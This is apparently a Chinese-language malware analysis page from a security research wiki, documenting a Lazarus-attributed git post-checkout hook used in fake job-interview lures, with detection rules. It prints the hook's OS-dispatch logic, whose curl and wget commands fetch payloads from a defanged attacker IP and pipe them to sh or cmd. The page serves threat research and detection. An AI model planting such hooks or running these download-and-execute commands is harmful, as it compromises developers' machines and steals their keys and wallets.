---
title: "APT 2026-07 朝鲜 Lazarus 组织三平台通吃恶意 Git Hook malicious_post-checkout.sh（一行 git checkout 同时收割 macOS/Linux/Windows 开发者实样）"
type: sample-analysis
track: "APT攻击"
platform: "Cross-Platform"
family: "Lazarus-GitHook-3OS"
sha256: "a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c"
first_seen: "2026-07-15"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\a129de4fd4f1374a\a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh"
local_archive_path: "C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip"
parent_page: "[APT] Lazarus Operation Dream Job LinkedIn假猎头带毒编程测试攻击.md"
attack_surface: ["SupplyChain-GitHook-PostCheckout-RCE", "CrossPlatform-3OS-Developer-Compromise"]
coercion_mechanisms: ["fake-developer-interview-git-repo-clone-or-checkout"]
evasion_techniques: ["ostype-triple-branch-darwin-linux-msys-dispatch", "fileless-curl-wget-pipe-sh-cmd", "zero-npm-run-git-hook-auto-trigger"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
analyzed_at: "2026-12-07"
---

# APT 2026-07 朝鲜 Lazarus 组织三平台通吃恶意 Git Hook malicious_post-checkout.sh（一行 git checkout 同时收割 macOS/Linux/Windows 开发者实样）

## 1. 样本档案与本地落盘索引

| 字段 | 实测核验值 |
| :--- | :--- |
| **SHA-256（解包实样）** | `a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c` |
| **归档 SHA-256（MalwareBazaar）** | `a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c` |
| **原始文件名 / 类型** | `malicious_post-checkout.sh` / `sh`（`500` B） |
| **所属赛道 / 平台 / 家族** | `APT攻击` / `Cross-Platform` / `Lazarus-GitHook-3OS` |
| **首次捕获日期 / 情报标签** | `2026-07-15` / `ContagiousInterview, DPRK, githook, Lazarus, sh` |
| **本地解包实样路径** | [a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/a129de4fd4f1374a/a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\unpacked\a129de4fd4f1374a\a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.sh`) |
| **本地原始加密归档路径** | [a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip) (`C:\my_huawei\端安全检测智能体\诱骗类调研wiki\corpus\samples\raw\a129de4fd4f1374a292bd8964df30c9e82c99bac680c4d36d6890fbf30ffac1c.zip`) |
| **挂载父页面** | [[[APT] Lazarus Operation Dream Job LinkedIn假猎头带毒编程测试攻击]] |

## 2. 实样深度逆向摘要

2026-07-15 与第 46/47 波 `stage2_payload.js`/`stage3_load.js` **同日捕获的朝鲜 `Lazarus` 供应链武器化 Git Hook `malicious_post-checkout.sh`**（仅 500 字节！）。该样本揭示了朝鲜 `Contagious Interview` 极具杀伤力的零运行触发机制：攻击者将仅 500 字节的 Shell 钩子埋入 `.git/hooks/post-checkout` 或 `pre-commit`，一旦开发者拉取或切换分支即根据 `$OSTYPE` 自动三路分流——**`darwin*`（macOS）** 执行 `curl -s hxxp://144[.]172[.]103[.]226/301/301m -L | sh`、**`linux*`** 执行 `wget -qO- .../301/301l | sh`、**`msys*/cygwin*`（Windows Git Bash）** 执行 `curl -s .../301/301w | cmd`，实现一套 500 字节钩子通吃全操作系统开发者终端！

## 3. 二进制 / 静态结构硬证据

- **载体格式与大小**：`sh` / `500` 字节
- **文件头魔数**：`0x23212f62`
- **提取网络指标（已去活）**：`hxxp://144[.]172[.]103[.]226/301/301l, hxxp://144[.]172[.]103[.]226/301/301m, hxxp://144[.]172[.]103[.]226/301/301w`
- 完整 500 字节三系统分发源码实证：`case "$OSTYPE" in darwin*) curl ... /301/301m | sh ;; linux*) wget ... /301/301l | sh ;; msys*|cygwin*) curl ... /301/301w | cmd ;; esac`。

## 4. 真实诱导与攻击链还原

以高薪远程面试代码审查邀请开发者克隆/检出带恶意 Git Hook 配置的项目 -> `git checkout` / `git commit` 自动触发 `malicious_post-checkout.sh` -> 按宿主 OS 精准拉取对应平台无文件后门 -> 窃取源码、SSH/云端密钥与加密货币钱包。

## 5. 四层端侧检测架构可解决性映射（`SG` / `HSDR` / `page-tagger` / `3B-Agent`）

- **可覆盖检测层**：`SG + HSDR + 3B-Agent`
- **分层拦截落点与评审支撑**：`SG` 针对 `.git/hooks/*` 或项目脚本内出现 `case "$OSTYPE"` + 裸 IP `curl/wget ... | sh/cmd` 100% 静态判黑；`HSDR` 对 `git` 子进程发起外部裸 IP 管道执行命令零容忍拦截。
